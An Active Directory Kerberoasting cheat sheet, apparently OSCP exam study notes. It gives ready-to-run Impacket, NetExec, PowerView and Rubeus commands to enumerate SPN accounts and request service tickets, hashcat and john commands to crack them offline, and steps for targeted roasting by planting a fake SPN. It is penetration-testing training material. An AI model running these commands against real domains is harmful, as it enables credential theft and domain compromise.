# Kerberoasting

## When

An account has a **Service Principal Name (SPN)** registered. Any domain user can request a service ticket for it, and the ticket is encrypted with the service account's password hash.

## Goal

Get the TGS-REP of a service account and crack it offline. No elevated rights are needed to request the ticket.

## How it works

1. You ask the KDC for a service ticket for a target SPN (`TGS-REQ`).
2. The KDC returns a `TGS-REP` encrypted with the **service account's** password hash.
3. You crack that hash offline: no lockout, no failed logon on the target.

> The attack works best against SPNs running under a **user account**, because those passwords are often weak and old. SPNs under machine accounts (`MACHINE$`) have long random passwords and are not worth cracking.

## Enumeration

### Find the accounts with an SPN

```shell
impacket-GetUserSPNs -dc-ip <dc-ip> <domain>/<user>:'<pass>'
```

> Without `-request` this only lists the SPNs and their accounts: useful to see what is worth attacking.

```shell
nxc ldap <dc> -u <user> -p '<pass>' -d <domain> --query "(&(objectClass=user)(servicePrincipalName=*))" "sAMAccountName servicePrincipalName"
```

> NetExec equivalent, without Impacket.

```powershell
Get-DomainUser -SPN | select samaccountname,serviceprincipalname
```

> PowerView, from a host. BloodHound shows the same accounts as **Kerberoastable**.

## Attacks

### 1. From Kali (Impacket)

```shell
impacket-GetUserSPNs -request -dc-ip <dc-ip> <domain>/<user>:'<pass>' -outputfile kerb.hash
```

> `-request` is what asks for the tickets. Without it you only get the list.

```shell
impacket-GetUserSPNs -request -dc-ip <dc-ip> <domain>/<user>:'<pass>' -request-user <target-user> -outputfile kerb.hash
```

> `-request-user` targets a single account, which keeps the noise down.

### 2. From the target (Rubeus)

```powershell
.\Rubeus.exe kerberoast /outfile:kerb.hash
```

```powershell
.\Rubeus.exe kerberoast /user:<target-user> /nowrap
```

> `/nowrap` keeps each hash on one line, so it survives copy-paste. `/user:` targets one account.

### 3. Crack

```shell
hashcat -m 13100 kerb.hash <wordlist> -r <rule>
```

> `-m 13100` is `Kerberos 5, etype 23, TGS-REP`. The hash starts with `$krb5tgs$23$`.

```shell
john --wordlist=<wordlist> kerb.hash
```

> John detects the format automatically. Use it when hashcat has driver problems.

> `--force` is only needed when hashcat refuses to start (no OpenCL device). On a normal Kali VM it is not required.

## Clock skew

```text
KRB_AP_ERR_SKEW (Clock skew too great)
```

```shell
sudo timedatectl set-ntp off
sudo rdate -n <dc-ip>
```

> Kerberos rejects requests with more than 5 minutes of difference. `rdate` is in the default Kali install; `ntpdate` is not. Sync before every Kerberos attack, not only when it fails.

## Targeted Kerberoasting

With `GenericWrite` or `GenericAll` on a user, you can set an SPN on that account, roast it, and then remove the SPN.

```powershell
Set-DomainObject -Identity <target-user> -Set @{serviceprincipalname='fake/spn'}
```

> PowerView required. The SPN does not need to point to a real service: the KDC only needs it to exist.

```shell
impacket-GetUserSPNs -request -dc-ip <dc-ip> <domain>/<user>:'<pass>' -request-user <target-user> -outputfile kerb.hash
```

```powershell
Set-DomainObject -Identity <target-user> -Clear serviceprincipalname
```

> **Remove the SPN afterwards.** Leaving it is a change to the domain, and the exam rules forbid destructive modifications.

## Dangerous Settings

```text
SPN on a user account              # Kerberoastable
Weak service account password      # cracks offline in minutes
Old password, never rotated        # same
GenericWrite on a user             # targeted Kerberoasting
No monitoring on TGS requests      # the attack is quiet
```

## Next

| Finding | Go to |
| --- | --- |
| Hash cracked | reuse the password, then `nxc smb <range>` |
| Service account is Domain Admin | dump the DC |
| Account without pre-auth | [[AS-REP Roasting\|AS-REP Roasting]] |
| Replication rights | [[DCSync\|DCSync]] |

## Related

- [[AS-REP Roasting|AS-REP Roasting]]
- [[DCSync|DCSync]]
- [[Rubeus|Rubeus]]
- [[Notes Theory|Notes Theory]]
- [[OSCP/TTP/🗄️ Active Directory/Playbook|Assumed Breach]]
